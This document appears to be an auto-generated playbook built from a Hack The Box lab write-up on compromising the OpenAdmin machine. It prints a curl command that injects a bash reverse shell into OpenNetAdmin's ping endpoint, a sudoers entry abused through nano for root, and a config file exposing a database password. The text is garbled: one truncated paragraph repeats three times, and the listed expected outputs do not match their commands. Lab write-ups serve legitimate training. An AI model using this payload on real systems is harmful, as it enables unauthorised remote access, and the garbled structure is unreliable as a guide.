# OpenAdmin - Linux (Easy)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4D9230FAC01C683E`
> Repository: darth-web/HackTheBox
> Original path: OpenAdmin/Readme.md
> Source: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/OpenAdmin/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This was a relatively straightforward box to compromise with an interesting privilege escalation vector. I was able to get an initial low-level shell and exploit reused database credentials to progress further. Nano is able to be run as sudo and I am able to exploit this to get a root shell.

## Concept

This was a relatively straightforward box to compromise with an interesting privilege escalation vector. I was able to get an initial low-level shell and exploit reused database credentials to progress further. Nano is able to be run as sudo and I am able to exploit this to get a root shell.

## Objective

Reproduce the documented solution for OpenAdmin - Linux (Easy) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Port 80 (HTTP)
- Port 80 (HTTP) (command 2)
- Port 80 (HTTP) (command 3)

## Tools

nmap, gobuster, curl, netcat, file, john, docker

## Phases

### enumeration: Enumeration

Having added the $machine_IP to the /etc/hosts file, I used Rustscan to pick up open ports which were then fed to Nmap for a more thorough scan This resulted in two ports - 22 (SSH) and 80 (HTTP). I initially targeted Port 80 as SSH isn't usually a priority (I usually try password guessing - admin, root, box name and default passwords and they didn't work this time around).

**Expected:** rustscan -a $machine_IP -- -A -sV -sC -T4 -v

-sC - Script Scan
-sV - Version Scan
-T4 - Timing Template
-A  - Aggresive Scan Options
-vv - Verbosity level

.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
🌍HACK THE PLANET🌍

[~] The config file is expected to be at "/root/.rustscan.toml"
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
[!] Your file limit is very small, which negatively impacts RustScan's speed. Use the Docker image, or up the Ulimit with '--ulimit 5000'. 
Open $machine_IP1:22
Open $machine_IP:80

PORT   STATE SERVICE REASON         VERSIO

### analysis: Port 80 (HTTP)

Navigating to the landing page on port 80 reveals a base Apache landing page and checking the page source didn't reveal anything interesting. I then ran Gobuster on the target. The artwork directory was a standard blog with /music also being a lorem ipsum text webpage with not much in the way of interesting findings. I am unable to create an account but the login form leads me to an /ona directory that wasn't previously there in my Gobuster results. This logs me in as a guest and provides a vers

```bash
curl -s -d "xajax=window_submit&xajaxr=1574117726710&xajaxargs[]=tooltips&xajaxargs[]=ip%3D%3E;bash -c 'bash -i >%26 /dev/tcp/$host/9999 0>%261'&xajaxargs[]=ping"  http://$machine_IP/ona/
```

**Expected:** openadmin                                                                                                                 
127.0.0.1 localhost
{target_ip} openadmin

**Fallback:** if nothing else pans out.

### analysis: Port 80 (HTTP) (command 2)

Navigating to the landing page on port 80 reveals a base Apache landing page and checking the page source didn't reveal anything interesting. I then ran Gobuster on the target. The artwork directory was a standard blog with /music also being a lorem ipsum text webpage with not much in the way of interesting findings. I am unable to create an account but the login form leads me to an /ona directory that wasn't previously there in my Gobuster results. This logs me in as a guest and provides a vers

Documented artifact:
Sudoers file: /etc/sudoers.d/joanna is readable                                                                           
joanna ALL=(ALL) NOPASSWD:/bin/nano /opt/priv

**Expected:** openadmin                                                                                                                 
127.0.0.1 localhost
{target_ip} openadmin

**Fallback:** if nothing else pans out.

### analysis: Port 80 (HTTP) (command 3)

Navigating to the landing page on port 80 reveals a base Apache landing page and checking the page source didn't reveal anything interesting. I then ran Gobuster on the target. The artwork directory was a standard blog with /music also being a lorem ipsum text webpage with not much in the way of interesting findings. I am unable to create an account but the login form leads me to an /ona directory that wasn't previously there in my Gobuster results. This logs me in as a guest and provides a vers

Documented artifact:
www-data@openadmin:/tmp$ cat /opt/ona/www/local/config/database_settings.inc.php
 
  array (
    'databases' => 
    array (
      0 => 
      array (
        'db_type' => 'mysqli',
        'db_host' => 'localhost',
        'db_login' => 'ona_sys',
        'db_passwd' => 'n1nj4W4rri0R!',
        'db_database' => 'ona_default',
        'db_debug' => false,
      ),
    ),
    'description' => 'Default data context',
    'context_color' => '#D3DBFF',
  ),
);

**Expected:** openadmin                                                                                                                 
127.0.0.1 localhost
{target_ip} openadmin

**Fallback:** if nothing else pans out.

## Source

- Repository: `darth-web/HackTheBox`
- Path: `OpenAdmin/Readme.md`
- Commit: `6b3727180d967815cad4c88509526ae037cb87e2`
- URL: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/OpenAdmin/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
